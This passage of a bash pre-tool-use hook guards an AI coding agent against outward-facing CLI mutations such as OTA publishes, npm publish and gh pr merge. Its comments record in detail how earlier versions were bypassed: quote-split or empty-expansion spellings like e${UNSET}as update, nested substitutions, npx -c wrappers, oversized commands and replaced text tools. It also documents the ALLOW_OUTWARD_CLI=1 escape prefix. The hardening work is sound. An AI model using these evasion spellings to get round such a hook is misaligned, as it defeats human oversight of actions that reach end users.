    [ "$_OUT_CRUDE_VANISHED" = "$t" ] || t="$t
$_OUT_CRUDE_VANISHED"
  fi
  t=${t//\'/}; t=${t//\"/}; t=${t//\\/}; t=${t//\$/}
  # Command-word patterns — case-INSENSITIVE (macOS APFS resolves `EAS`).
  #
  # THE `workspaces?` ALTERNATIVE IS DEGRADED-PATH-ONLY, AND SAYING SO IS THE POINT.
  # It covers `yarn workspace <ws> run <otascript>` and its bare-script twin. It changes NOTHING on
  # the normal path -- this whole function is reached only from the four degraded entry points
  # (no jq, jq extraction failure, lib unsourceable, blanking returned empty), so the precise
  # anchors handle those rows there via _OUT_WS_SCOPE. An earlier revision of the comment in
  # test-guard-outward-cli.sh claimed this alternative was what let those rows reach an anchor
  # AT ALL; a round-2 review mutation-tested it, removed just this alternative, and measured
  # ZERO normal-path movement. A justification a maintainer can disprove in one test makes the
  # line EASIER to delete than no justification, which is why it is restated here rather than
  # merely corrected. What deleting it actually costs is measured and pinned: on all three
  # degraded fixtures both rows go base ALLOW / with-alternative DENY / without-alternative
  # ALLOW, asserted below through nojq_hook / nolib_hook / noawk_hook.
  #
  # ITS SPAN IS BOUNDED, AND THAT IS A CORRECTION. The first revision put `[^;&|]*` between the
  # scope word and the script name, which spans arbitrary intervening WORDS -- so an ordinary
  # monorepo command that merely NAMES the script later in the same clause denied on the
  # degraded paths (a test filter, a lint `--message`). Four such rows were measured. Every
  # sibling alternative in this regex uses two-token adjacency or a REPEATED-FLAG absorber
  # (`-{1,2}[^[:space:]]*`) -- except one, `eas[^a-zA-Z]+build[^;&|]*--auto-submit`, which uses
  # an arbitrary word gap.
  # NO RULE IS STATED HERE, AND THAT IS DELIBERATE. Three revisions of this block each asserted
  # a universal about these patterns and each was refuted by one command:
  #   "never an arbitrary word gap"          -- refuted by the --auto-submit sibling above
  #   "a flag cannot collide with prose"     -- refuted by
  #       git commit -m 'we should never run eas build --auto-submit in CI'   DENY (degraded)
  #   "no value slot reaches past `run`"     -- refuted by the second _OUT_FLAG_RUN in the
  #                                             run-form anchors, found by reading them
  # The MEASURED rows, which is all this block now claims: the unbounded workspace span denied
  # four ordinary monorepo commands that merely named the script; the bounded span denies none
  # of them; the --auto-submit sibling denies one prose phrasing and allows the script-name
  # twin. Whatever intuition those rows suggest, run the pair before writing it down as a rule
  # -- on this file the intuition has been wrong three times out of three. The span now mirrors the precise _OUT_WS_SCOPE: ONE non-space workspace token, then
  # flag tokens, then an optional `run`/`exec`, then flag tokens. Over-denial on a degraded path
  # is still over-denial: it is the failure that gets a guard switched off rather than fixed.
  #
  # EACH FLAG TOKEN MAY CARRY A VALUE, and that is the second correction. The first bounded
  # revision matched BARE flags only, so a flag whose value is a separate letter-bearing token
  # broke the absorber and `<pm> workspace <ws> --cwd <dir> run <otascript>` slipped. Note the
  # shape of that bug: `--jobs 4 run <otascript>` still denied, because a DIGIT is non-alphabetic
  # and `[^a-zA-Z]+` swallows it -- so "I tested a flag with a value" would have been a true
  # sentence and a useless test. The value must contain a LETTER to expose it.
  # The root cause is an asymmetry between the two paths rather than anything about workspaces:
  # the precise path's _OUT_FLAG_RUN has always absorbed flag+value pairs and this crude mirror
  # never did. `yarn --cwd <dir> run <otascript>`, with no workspace word at all, is ALLOW on
  # origin/main too -- the class predates this arm, and this fix closes it only where the
  # workspace alternative reaches.
  # ACCEPTED, MEASURED TRADE: `<pm> workspace <ws> --flag <oneword> <otascript>` now denies.
  # That is the same token shape as `<pm> workspace <ws> --silent <otascript>`, which SHOULD
  # deny -- a scope, a flag, and the OTA script as the final word -- so the crude path cannot
  # tell them apart and takes the dangerous reading. Two words between the flag and the script
  # (`--message wrote docs about <otascript> today`) allow, which is the ordinary prose case.
  grep -Eqi 'eas[^a-zA-Z]+(update|publish|submit)|eas[^a-zA-Z]+update:(delete|edit|republish|revert-update-rollout|roll-back-to-embedded|rollback)|eas[^a-zA-Z]+(channel|branch):(create|edit|delete|rename)|eas[^a-zA-Z]+build[^;&|]*--auto-submit|railway[^a-zA-Z]+(up|deploy|redeploy|restart|down|delete|remove|rm|run)|railway[^a-zA-Z]+(variable|variables|vars|var)[^a-zA-Z]+(set|delete)|railway[^a-zA-Z]+(service|environment)[^a-zA-Z]+delete|npm[^a-zA-Z]+publish|(npm|pnpm|yarn)[^a-zA-Z]+workspaces?[^a-zA-Z]+[^;&|[:space:]]+([^a-zA-Z]+-{1,2}[^[:space:]]*([^a-zA-Z]+[^-[:space:]][^[:space:]]*)?)*([^a-zA-Z]+(run|exec))?([^a-zA-Z]+-{1,2}[^[:space:]]*([^a-zA-Z]+[^-[:space:]][^[:space:]]*)?)*[^a-zA-Z]+update:(preview|production)|(npm|pnpm|yarn)([^a-zA-Z]+-{1,2}[^[:space:]]*)*[^a-zA-Z]+(run(-s?c?r?i?p?t?)?|rum|ur|urn)([^a-zA-Z]+-{1,2}[^[:space:]]*)*[^a-zA-Z]+update:(preview|production)|(yarn|pnpm)([^a-zA-Z]+-{1,2}[^[:space:]]*)*[^a-zA-Z]+update:(preview|production)|gh[^a-zA-Z]+pr[^a-zA-Z]+(merge|close|edit|ready|reopen|review|lock|unlock|update-branch|revert)|gh[^a-zA-Z]+release[^a-zA-Z]+(create|delete|delete-asset|edit|upload)|gh[^a-zA-Z]+repo[^a-zA-Z]+(create|delete|archive|unarchive|edit|rename|sync|fork)|gh[^a-zA-Z]+api[^a-zA-Z]' <<< "$t" && return 0
  # Flag-correlated patterns — case-SENSITIVE (a case-insensitive `-R` would
  # false-match the `-r` inside `--remove-reviewer`).
  grep -Eq 'gh[^a-zA-Z]+pr[^a-zA-Z]+(create|comment)([^;&|]|&[0-9-]|&[<>]|[<>]&|&?[<>]+&?[|!])*(--repo|-R)' <<< "$t" && return 0
  return 1
}

# Raw-envelope form of the inline "ALLOW_OUTWARD_CLI=1 <command>" bypass, for
# the paths that never obtain a decoded $CMD (no-jq; jq-extraction failure).
# The leading-cd form (see _OUT_CD_BYPASS_RE below) is accepted here only for an
# UNQUOTED literal folder: the folder class excludes `"` and `\`, so the raw JSON
# text and the decoded command are the same characters and no unescaping is needed.
_OUT_RAW_CD_BYPASS_RE='"command":"cd[[:blank:]]+[^[:space:];&|<>()$`'"'"'"\]+[[:blank:]]*(&&|;)[[:blank:]]*ALLOW_OUTWARD_CLI=1 '
# _OUT_SW_DEPTH is this hook's own count of wrapper levels: unset or 0 in the first run, 1 and
# 2 in the runs it starts on quoted bodies (further down). Any other value came from outside,
# and each reader took it differently: 0999999999999999999999 passed a digits-only check,
# broke the arithmetic for the next level, and the body went unread (a wrapped DELETE was
# allowed); 00 was "not the first run" here and a number there (rows ND5l). So it is settled
# once, before the first reader: anything but 0, 1 or 2 is 2, where a wrapper is refused.
case "${_OUT_SW_DEPTH:-0}" in 0|1|2) ;; *) _OUT_SW_DEPTH=2 ;; esac
raw_inline_bypass() {
  [ "${_OUT_SW_DEPTH:-0}" = 0 ] || return 1
  case "$1" in *'"command":"ALLOW_OUTWARD_CLI=1 '*) return 0 ;; esac
  [[ "$1" =~ $_OUT_RAW_CD_BYPASS_RE ]] && return 0
  return 1
}

# Without jq we cannot parse the envelope or run the precise matcher. Fail
# CLOSED only for a raw payload that plausibly names one of the outward verbs
# above (mirrors git-safety.sh's own no-jq fallback) — an unrelated Bash call
# with none of these substrings is unaffected.
if ! command -v jq >/dev/null 2>&1; then
  INPUT=$(cat)
  # Inline "ALLOW_OUTWARD_CLI=1 <command>" prefix — see the note below the
  # jq-available branch for why this is a SEPARATE check from the ambient
  # env-var one above.
  raw_inline_bypass "$INPUT" && exit 0
  if grep -Eq '"tool_name"[[:space:]]*:[[:space:]]*"Bash"' <<< "$INPUT" \
     && crude_smells_outward "$INPUT"; then
    printf '%s' '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"guard-outward-cli: jq unavailable - failing closed for a command that looks like an outward-facing CLI mutation. Bypass: ALLOW_OUTWARD_CLI=1."}}'
  fi
  exit 0
fi

# Defined BEFORE the envelope extraction below so the jq-failure fallbacks can
# use it. Safe: jq is confirmed present at this point (the no-jq branch above
# already returned), and this function is never reached from that branch.
#
# deny() builds its JSON inside `$(...)` first and marks the decision only when the text holds
# the deny (2026-11-24): a jq that fails or ends its shell then leaves the hook undecided and
# no_decision below answers. The reason is cut at 8000 characters (one argv entry over 128 KB
# is E2BIG on Linux). Written to fd 9, the hook's own stdout saved here: the shell can end
# inside a command whose stdout is redirected, and the trap would inherit that redirect.
exec 9>&1
DECIDED=""
deny() {
  local j r="$1"
  [ "${#r}" -gt 8000 ] && r="${r:0:8000} [... reason cut at 8000 characters]"
  j=$(jq -n --arg r "$r" \
    '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":$r}}' 2>/dev/null) || j=""
  case "$j" in
    *'"permissionDecision": "deny"'*)
      # Signals are ignored from here to the exit: one that landed between the mark and the
      # print ran the handler, which saw DECIDED set and left with nothing printed.
      trap '' TERM INT HUP PIPE ALRM USR1 USR2 QUIT ABRT XCPU XFSZ VTALRM PROF SYS IO
      trap '' PWR 2>/dev/null || :
      trap '' STKFLT 2>/dev/null || :
      DECIDED=1; printf '%s\n' "$j" >&9 ;;
  esac
  exit 0
}
# allow: the intended silent way out ("not an outward-facing mutation", or an honored bypass).
# Silent in the first run only. A run on wrapper bodies (_OUT_SW_DEPTH 1 or 2, further down)
# prints _OUT_SW_JUDGED here, once it has read its command: the run above takes that exact
# line, and nothing else, as "read and found nothing to deny" (rows ND5m). no_decision does not
# come through here, so a run that ended early never prints it.
_OUT_SW_JUDGED='guard-outward-cli: judged'
_OUT_CMD_READ=""
allow() {
  DECIDED=1
  [ "${_OUT_SW_DEPTH:-0}" = 0 ] || [ -z "$_OUT_CMD_READ" ] || builtin printf '%s\n' "$_OUT_SW_JUDGED" >&9
  exit 0
}

INPUT=$(cat)
# From here to the end, the hook's shell must not end without a decision (2026-11-24). A
# PreToolUse hook that ends silently is an ALLOW, so anything that ended this shell early was
# a bypass, each measured: a lib that exits when sourced (both were sourced with no probe), a
# lib function that exits when called in this shell (cmd_fastpath_has), a signal, a deny()
# that could not print. DECIDED is set only by deny() and allow(). Any other end runs
# no_decision, which denies when the command (or, before it was read, the raw envelope) passes
# the crude smell test this hook already uses on its degraded paths, and stays silent
# otherwise, so a broken hook does not block every ordinary command. The trap is not inherited
# by `$(...)`. Not covered: a lib that replaces the trap, sets DECIDED, redefines a function
# defined above this point, or closes fd 9; SIGKILL and the fault signals
# (docs/harness-residuals.md).
no_decision() {
  [ -n "$DECIDED" ] && return 0
  DECIDED=1
  if crude_smells_outward "${CMD:-$INPUT}"; then
    builtin printf '%s' '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"deny","permissionDecisionReason":"guard-outward-cli: the hook ended before it reached a decision (a helper under .claude/hooks/lib/ ended the hook, or the hook was interrupted) on a command that looks like an outward-facing CLI mutation, so it cannot say this is safe to run. Fail-closed. Bypass: ALLOW_OUTWARD_CLI=1 as the first text of the command."}}' >&9
  fi
  exit 0
}
trap no_decision EXIT
# A trapped signal would otherwise RETURN to the interrupted command; end the shell instead.
# PWR and STKFLT do not exist in macOS bash, so each is set on its own line that may fail.
trap 'no_decision; exit 0' TERM INT HUP PIPE ALRM USR1 USR2 QUIT ABRT XCPU XFSZ VTALRM PROF SYS IO
trap 'no_decision; exit 0' PWR 2>/dev/null || :
trap 'no_decision; exit 0' STKFLT 2>/dev/null || :

# lib_loads <file>: source it in a subshell first. A lib that exits, fails under this file's
# `set -u`, changes the shell options (errexit left on), or leaves a function named like a
# builtin or a command this hook calls counts as missing. TWIN of git-safety.sh's lib_loads
# and _gs_no_shadow. The shadow check runs through `builtin`, so a lib that defines a function
# called `builtin` defeats it (listed as open in docs/harness-residuals.md).
_OUT_NO_SHADOW=(. : '[' break builtin cd command compgen continue declare echo eval exec exit
  export false kill local printf pwd read readonly return set shift shopt source test trap true
  type typeset unset wait cat ls grep jq awk sed tr sort dirname head wc tail)
_out_no_shadow() {
  for _out_f in "${_OUT_NO_SHADOW[@]}"; do
    builtin declare -F -- "$_out_f" >/dev/null 2>&1 && builtin return 1
  done
  builtin return 0
}
lib_loads() {
  [ "$(_o="$-:$SHELLOPTS"; { . "$1"; } >/dev/null 2>&1; _out_no_shadow && [ "$-:$SHELLOPTS" = "$_o" ] && printf loaded)" = loaded ]
}
# A jq EXTRACTION failure is not the same as "no jq". The previous version
# spelled both as `|| exit 0` — so malformed JSON, an absent `tool_name`, or a
# renamed envelope field ALLOWED everything, while the no-jq path fails CLOSED
# on the identical input. Fall back to the same crude smell test instead.
if ! TOOL=$(printf '%s' "$INPUT" | jq -re '.tool_name' 2>/dev/null); then
  raw_inline_bypass "$INPUT" && allow
  if crude_smells_outward "$INPUT"; then
    deny "guard-outward-cli: the hook envelope's .tool_name could not be read (malformed JSON or a changed envelope shape) - failing closed via the crude smell test for a payload that looks like an outward-facing CLI mutation. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  allow
fi
[ "$TOOL" = "Bash" ] || allow
if ! CMD=$(printf '%s' "$INPUT" | jq -re '.tool_input.command' 2>/dev/null); then
  raw_inline_bypass "$INPUT" && allow
  if crude_smells_outward "$INPUT"; then
    deny "guard-outward-cli: the hook envelope's .tool_input.command could not be read (malformed JSON or a changed envelope shape) - failing closed via the crude smell test for a payload that looks like an outward-facing CLI mutation. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  allow
fi
# Only a command that holds text: a run on wrapper bodies is never handed an empty one.
[ -z "$CMD" ] || _OUT_CMD_READ=1

# Inline "ALLOW_OUTWARD_CLI=1 <command>" prefix — the documented single-command
# escape hatch. This is a SEPARATE check from the ambient `[ -n "$ALLOW_OUTWARD_CLI" ]`
# ambient bypass above: a PreToolUse hook runs in its OWN process, spawned
# BEFORE the gated command's own shell ever executes — so a `VAR=val cmd`
# assignment typed as a prefix on the Bash tool_input.command string never
# reaches this hook's environment; it only takes effect once (if) the
# command itself runs, which is too late for a check that must run first.
# Recognizing the literal prefix in the command STRING is the only way to
# honor it as "one command" (mirrors git-safety.sh's INLINE_BYPASS pattern
# for SKIP_WORKTREE_CONTRACT=1).
#
# It may also come right after ONE leading `cd <folder>` joined by `&&` or `;`
# (owner decision 2026-10-16; `cd /repo && ALLOW_OUTWARD_CLI=1 …` was the shape
# that kept getting denied). Nothing else may precede it. The folder is a single
# word: single-quoted, double-quoted without `$`/backtick/`\`, or bare without
# shell metacharacters. That restriction is the whole safety argument: an honored
# bypass lets the ENTIRE string run, so the text before it must be unable to run
# anything — `cd $(eas update …) && ALLOW_OUTWARD_CLI=1 true` must not pass, and
# `cd "$WT" && …` is refused for the same reason (use the literal path). A
# character missing from the folder class only keeps a deny, never adds an allow.
# `[[:blank:]]` (space/tab), never `[[:space:]]`: a newline after `cd` would end
# the cd and turn the "folder" into a command. Builtin `[[ =~ ]]`, no fork: this
# runs on every Bash call, ahead of the fast path. TWIN: git-safety.sh INLINE_BYPASS.
_OUT_CD_BYPASS_RE='^cd[[:blank:]]+('"'"'[^'"'"']*'"'"'|"[^"$`\]*"|[^[:space:];&|<>()$`'"'"'"\]+)[[:blank:]]*(&&|;)[[:blank:]]*ALLOW_OUTWARD_CLI=1 '
# Not in a string-wrapper child (_OUT_SW_DEPTH, below): its input is the bodies of quoted
# strings, and `bash -c 'ALLOW_OUTWARD_CLI=1 eas update'` is not the command's first text.
if [ "${_OUT_SW_DEPTH:-0}" = 0 ]; then
  case "$CMD" in "ALLOW_OUTWARD_CLI=1 "*) allow ;; esac
  [[ "$CMD" =~ $_OUT_CD_BYPASS_RE ]] && allow
fi

# Fork-free: a $(cd ...) subshell here would be the ENTIRE added cost of reaching the shared
# fast-path helper below (measured ~1.9ms/call; sourcing itself is free) — this HERE now runs
# on every Bash tool call, not just ones that already matched the old inline filter. The
# */*) arm is load-bearing: a bare "${BASH_SOURCE[0]%/*}" returns the filename unchanged when
# invoked with no slash, the source below then fails, and (absent the fall-through design
# below) could silently skip this DENY gate.
case "${BASH_SOURCE[0]}" in */*) HERE="${BASH_SOURCE[0]%/*}" ;; *) HERE=. ;; esac

# Necessary-substring fast path via the shared helper (lib/fastpath-filter.sh)
# (project_per_bash_hook_overhead). This hook runs on EVERY Bash tool call, so it must reject
# the common case before doing any real work — before sourcing cmd-detect.sh and before
# either awk pass.
#
# TWO STAGES, and the second one is why this is correct. The single-stage raw
# `case "$CMD"` this replaces was justified as "cmd_bare only BLANKS characters,
# never inserts/moves them, so this is a strict superset". That was true of
# cmd_bare and FALSE of cmd_words, which DELETES quote characters and therefore
# synthesises needles absent from raw text: `e"a"s update` contains no `eas`, so
# the filter exited 0 and the verb published an OTA (review, 2026-08-16).
# See lib/fastpath-filter.sh for the full two-stage soundness argument.
#
# Matched under `nocasematch` because the predicates below are case-insensitive: a
# case-SENSITIVE fast path would exit 0 on `EAS update` before any of them ran. The shopt
# bracketing stays tightly scoped to just this call — lib/fastpath-filter.sh's
# cmd_fastpath_has does not (and, in bash 3.2, cannot) toggle it itself. (`pnpm` needs no
# entry of its own — it contains `npm`. `bunx` needs no entry of its own — it contains `bun`.)
#
# `*npx*`/`*bun*` ADDED 2026-09-16 (round-2 security review of the launcher-family axis
# below). Every launcher-family/path-qualified deny() check — INCLUDING GAP-1's
# ambiguous-flag check, whose own deny message claims it fires "UNCONDITIONALLY" — sits
# entirely behind this pre-filter. `npx`/`bunx`/`bun x`/`bun run` are launcher WORDS, not
# gated BINARY names, so a command like `npx --package=eas-cli -c 'eas update --branch
# preview'` never contains any of the five original needles anywhere in its text — the
# whole hook exited here, before GAP-1's regex (or any other launcher-family check) was
# ever evaluated. Measured ALLOW pre-fix for exactly the launcher forms and target names
# the launcher-family axis exists to cover: `npx --package=my-tool -c '...'`, `npx -p
# my-tool -- update --branch preview`, `bunx --package=my-tool -c '...'`. This is a
# DIFFERENT layer than the other GAP fixes below — those are regex-coverage gaps in the
# slow path; this is the slow path never being REACHED at all for two of the axis's own
# launcher forms.
#
# If the helper is unsourceable, do NOT exit here — fall through to the lib/cmd-detect.sh
# check below, which already has its own tested fail-closed handling (crude_smells_outward);
# losing the cheap pre-filter only costs performance in that (broken-install) case, never a
# decision.
# The lib is sourced and cmd_fastpath_has called INSIDE one `$(...)` (2026-11-24), never in the
# hook's own shell: sourced there, a lib that exits took the hook with it, and so did a
# cmd_fastpath_has that exits. The answer is the function's rc as text. Only a clean "1" (no
# needle present) may take the fast way out. Empty means the lib exited, left a shell option
# changed or a shadowing function (the lib_loads test, inlined here to keep this at ONE fork
# per Bash call, about 1 ms), or the function did not return: then the full evaluation below
# runs, as with no filter at all. nocasematch is set inside that subshell only.
if :; then
  # THE NEEDLE LIST IS A SECOND GATE, and a deep check for a token absent from it is dead code
  # that reads as live. Round 6 added node/bun/deno to the OTA-script runner alternation; `bun`
  # denied and `node --run update:production` / `deno task update:production` did not, because
  # `*bun*` is a needle here and `*node*`/`*deno*` are not -- the deep clause was never reached.
  # The runner is the WRONG needle to add: `*node*` matches `node_modules`, which appears in
  # most commands in this repo, so it would neuter the pre-filter it belongs to. The SCRIPT NAME
  # is the precise one -- rare, and the actual target of the clause.
  _OUT_FP_RC=$(_o="$-:$SHELLOPTS"; { . "$HERE/lib/fastpath-filter.sh"; } >/dev/null 2>&1
    _out_no_shadow && [ "$-:$SHELLOPTS" = "$_o" ] && declare -F cmd_fastpath_has >/dev/null || exit 0
    shopt -s nocasematch; cmd_fastpath_has "$CMD" '*eas*' '*railway*' '*npm*' '*yarn*' '*gh*' '*npx*' '*bun*' '*update:preview*' '*update:production*' >/dev/null 2>&1; printf '%s' "$?")
  # _OUT_FP_RC is an EXIT-STATUS capture (0 = matched), not a boolean "found" flag — code
  # review, 2026-09-02: the old inline filter's `_OUT_FASTPATH=1` meant "matched"; this is
  # `$?` from cmd_fastpath_has, where 0 means "matched" — same polarity as the check below,
  # but the inverted-from-before meaning is a misreading trap for the next editor if the name
  # still reads as a boolean.
  # STAGE 3, guard-local (2026-09-06, security review of PR #926, finding C1).
  # DECLINE TO DECIDE rather than widen the strip. The helper's own two-stage
  # soundness argument is TYPED: "cmd_words only ever deletes those CHARACTERS
  # or inserts the placeholder letter `x` ... so stage 2 is a superset of what
  # cmd_words can produce BY CONSTRUCTION" (lib/fastpath-filter.sh:24-31, which
  # explicitly demands "re-verify this claim whenever cmd_words' character set
  # changes"). This hook now also reads $WORDS_VANISHED, which deletes whole
  # SPANS — a strictly larger operation than deleting characters — so stage 2
  # stopped being a superset the moment that rendering was wired in, and the
  # re-audit the header demands was not performed. MEASURED CONSEQUENCE:
  # `e${UNSET}as update --branch preview` reduces under stage 2 to `e{UNSET}as`,
  # never yields the `eas` needle, and exited HERE — before $WORDS_VANISHED was
  # ever computed. Silently ALLOWED; real argv is an OTA publish to end users,
  # the exact 2026-08-16 incident class. Same for `n${UNSET}pm publish` and
  # `g${UNSET}h pr merge 42`. Attribution control that isolates it to THIS line:
  # `cd gh-notes && e${UNSET}as update --branch preview` DENIES, differing only
  # by an unrelated literal `gh` substring restoring the stage-1 needle.
  #
  # WHY A RAW-TEXT SIGIL TEST IS A COMPLETE SUPERSET, not an approximation:
  # cmd_words_vanished's awk neutralises a construct only where one of the
  # sigils below appears in its input buffer, which is the RAW $CMD (it is
  # called as `cmd_words_vanished "$CMD"`, not through cmd_words) — and real
  # bash likewise requires those bytes ADJACENT and UNESCAPED in source text for
  # a live expansion at all (`e"$"{U}as` is the literal string `e${U}as`, not an
  # expansion; the awk's own backslash arm emits `\$` verbatim). So no
  # neutralisable construct can exist without one of them appearing literally
  # here. Over-broad only on inert spellings (an escaped or single-quoted
  # `${`), which is the deny-monotone direction.
  #
  # THE SET GREW ON 2026-09-06 and the reason is worth stating, because the
  # entry in DOCUMENTED RESIDUALS above previously asserted the fix for this
  # class lived entirely in lib/cmd-detect.sh's allow-list. THAT WAS NECESSARY
  # BUT NOT SUFFICIENT, and the lib fix was unreachable without this line:
  # `$!`, `$@`, `$*`, `$1`..`$9` and the ANSI-C `$'…'` respelling carry NONE of
  # the three original digraphs, so `e$1as update --branch preview` — an OTA
  # publish — missed stage 1 and stage 2 and took the cheap exit HERE, before
  # $WORDS_VANISHED was ever computed. Measured on this tree by running the real
  # cmd_fastpath_has and this very `case`, not inferred.
  #
  # THE COST WAS THE ONLY REASON NOT TO, and it is now measured rather than
  # asserted. The old entry declined on the grounds that "`$` alone appears in a
  # large share of real commands" — true of a bare `$`, false of this narrow
  # set. Over 28,469 real Bash tool calls harvested from this project's own
  # transcripts: the three original digraphs match 3,709 (13.0%); these
  # additions match 333 (1.2%); and only 238 (0.8%) are NEWLY pushed onto the
  # slow path, i.e. roughly +0.7 ms on the average Bash tool call. A bare
  # `$name` still takes the cheap exit and is still a documented residual — it
  # cannot split a token, because an ordinary identifier greedily absorbs the
  # following alphanumerics. That absorption argument is TRUE HERE and false for
  # the special parameters above, which is exactly the over-generalisation this
  # widening repairs.
  #
  # NOT pushed into cmd_fastpath_has: the other six hooks that share it read
  # only cmd_bare/cmd_words, so their superset claim still holds, and widening
  # the shared helper would move every one of them onto the slow path too.
  #
  # IT DECLINES. IT DOES NOT PARSE. If $CMD contains any of these sigils, this
  # hook does not take the cheap exit — full stop, no analysis of what the
  # constructs are or where they end.
  #
  # THREE ATTEMPTS TO BE CLEVERER THAN THIS EACH SHIPPED A LIVE OTA-PUBLISH
  # BYPASS, and the sequence is recorded because the next reader's instinct will
  # be to try a fourth. Each attempt deleted the spans and re-tested the needles,
  # trusting a text-only judgement about where each span ended:
  #   1. "deletes a SUPERSET of the spans cmd_words_vanished deletes, so it can
  #      only over-PASS" — defeated by a NESTED span, `e$(: $(:))as update
  #      --branch preview`. The argument reasoned about letters DESTROYED (which
  #      stage 1 does cover) while the failure is letters that FAIL TO REJOIN — a
  #      needle in no rendering stages 1-2 can see, because it never exists in
  #      raw text at all.
  #   2. "any quote inside the span body is ambiguous" — sound, and rejected for
  #      cost, which was the mistake.
  #   3. "an ODD count of a quote is ambiguous" — defeated by a quote of one type
  #      nested inside the other: in `e$(: '"' "a)b" )as update --branch preview`
  #      both counts are EVEN while the closer genuinely sits inside quotes. And
  #      defeated again by constructs carrying no sigil digraph at all, which no
  #      digraph-based enumeration can ever see: a bare `(` subshell
  #      (`e$( (echo) )as update`) and a `case` arm's `)`
  #      (`e$(case x in a) : ;; esac)as update`).
  # Composing (3)'s two gaps produced one command ALLOWED on all four execution
  # paths. The pattern is structural, not bad luck: deciding where a span ends
  # needs the depth- and quote-stateful scanner in lib/cmd-detect.sh, and this
  # code runs BEFORE that lib is sourced, by design. Any enumeration written here
  # is a guess about a grammar this position cannot read.
  #
  # THE COST IS REAL AND IS THE POINT. Measured: a span-carrying command goes
  # from ~16 ms to ~105-125 ms, and span-carrying commands are ~16% of this
  # project's harvested history — roughly +16 ms on the average Bash tool call,
  # on a hook that runs on every one of them (project_per_bash_hook_overhead).
  # Commands with NO span are untouched at ~16 ms. That is the price of not
  # guessing, and it is an owner's cost decision to revisit, not something to
  # optimize away a fourth time. If it must come down, the sound direction is to
  # make lib/cmd-detect.sh's real scanner reachable from here — not to
  # re-derive its grammar in `case` patterns.
  #
  # The OR composition still holds and is what keeps this local to reason about:
  # stage 3 runs only after 1 and 2 have both missed, so declining can only ever
  # ADD work and denies, never remove a pass they already found.
  if [ "$_OUT_FP_RC" = 1 ]; then
    case "$CMD" in
      *'${'*|*'$('*|*'`'*) : ;;   # a span may build a needle we cannot see here
      # A SPECIAL parameter or an ANSI-C respelling may do the same (2026-09-06).
      # Each is ONE character long, so it terminates against a following letter
      # instead of absorbing it, and each can expand to empty or respell a
      # character -- so each can rejoin two halves of a binary name or verb that
      # no needle in stage 1 or 2 can see. `$?`, `$$` and `$#` are deliberately
      # ABSENT: each is always set to a non-empty string, so cmd_words_vanished
      # leaves it verbatim by its own allow-list criterion and declining here
      # would buy nothing. `$0` is swept in by the digit class and is likewise
      # never deleted downstream -- declining on it costs a slow path, not a
      # verdict.
      *'$!'*|*'$@'*|*'$*'*|*'$'"'"*|*'$'[0-9]*) : ;;
      *) allow ;;
    esac
  fi
fi
# The text tools, checked on a known input (security review of #2265, 2026-12-06, on `main`
# too). Every matcher below reads awk, sed, grep or tr output and takes empty output, or a
# failed grep, as "nothing found". A replaced tool on PATH that exits 0 and prints nothing (awk,
# tr) or fails (sed, grep) therefore read a plain `gh api -X DELETE` as harmless: the awk one
# blanked the command in the inert-line pass, the sed one emptied the list of `gh api` clauses.
# One that answers this check wrong takes the crude smell test the other degraded paths use
# (when that test cannot smell a known `eas update` either, it denies: everything here holds a
# fast-path needle). awk ABSENT keeps its own path (the no-awk rows: the renderings come back
# empty and the empty-rendering check below takes the same smell test); a missing sed, grep or
# tr answers wrong. grep is checked again on the hook's largest pattern with -i once that is
# built (below `_OUT_NPMX_PREFIX`). NOT covered: a tool that answers these inputs right and
# others wrong (the inert-line pass is guarded on its own below; the rest is in
# docs/harness-residuals.md). One fork, about 3 ms.
_out_tools_ok() {
  local _o
  _o=$( { printf 'xab\n' | grep -oE 'a.' || printf 'G'; printf 'Ab\n' | tr 'A-Z' 'a-z'
    printf 'ab\n' | sed -E 's/^(a)b$/\1c/'; printf 'ab\n' | sed -n 's/^\(a\)b$/\1d/p'
    if command -v awk >/dev/null 2>&1; then printf 'a b\n' | awk '{ print $2 "e" }'; else printf 'be\n'; fi
  } 2>/dev/null | { _l=""; while IFS= read -r _x; do _l="$_l$_x,"; done; printf '%s' "$_l"; })
  [ "$_o" = "ab,ab,ac,ad,be," ]
}
# _out_tools_wrong: the verdict once a tool has answered wrong (here, and in the second check on
# a long pattern below). Ends the hook.
# The smell test is grep too, so it is first run on a command it must smell: when the same
# broken grep blinds it (a grep that fails on long patterns did), this denies outright.
_out_tools_wrong() {
  if ! crude_smells_outward 'eas update --branch preview' || crude_smells_outward "$CMD"; then
    deny "guard-outward-cli: one of the text tools this hook reads with (awk, sed, grep, tr on PATH) answered a known input wrong, so its matchers cannot be trusted. Failing closed via the crude smell test for a command that looks like an outward-facing CLI mutation. Bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
  fi
  allow
}
_out_tools_ok || _out_tools_wrong
# A command too large to read in time (2026-11-24). The quote-aware renderings below are
# quadratic in the command's length: measured on a quiet machine, 200 KB takes 3.3-3.7 s,
# 294 KB 6.9 s, 400 KB 13.7 s and 480 KB 19.9 s, against a 10 s hook timeout
# (.claude/settings.json). Past that the hook is killed before it answers. Everything that
# reaches this line either holds one of the fast path's needles or a span that could build one,
# so above 200000 characters this denies rather than start an evaluation it may not finish.
# Ordinary commands of any size left by the fast path above. The cap was 300000 against a
# timeout these lines said was 15 s; it was 10 s from the day the hook was registered until
# 2026-12-06 and is 30 s now (the cap was not raised with it).
# A command dense in `$(...)` or backtick substitutions costs about the same as plain text of
# its size since 2026-11-25: lib/cmd-detect.sh's deep renderings read every substitution body
# in one awk run instead of one awk each (2000 lines of two substitutions: 10.7 s -> 0.6 s).
if [ "${#CMD}" -gt 200000 ]; then
  deny "guard-outward-cli: this command is ${#CMD} characters long and names (or could build) an outward-facing CLI word; above 200000 characters the hook may not finish reading it inside its timeout, so it fails closed instead of timing out. Write the large content to a file with a file tool and run a short command, or bypass: ALLOW_OUTWARD_CLI=1 (one command; it must be the first text, or come right after a single leading cd <folder> &&)."
fi
# A command of too many lines (security review, 2026-11-25, on `main` too). Every awk that
# reads the whole command appends to its buffer once per line (`buf = buf $0 "\n"`), so the
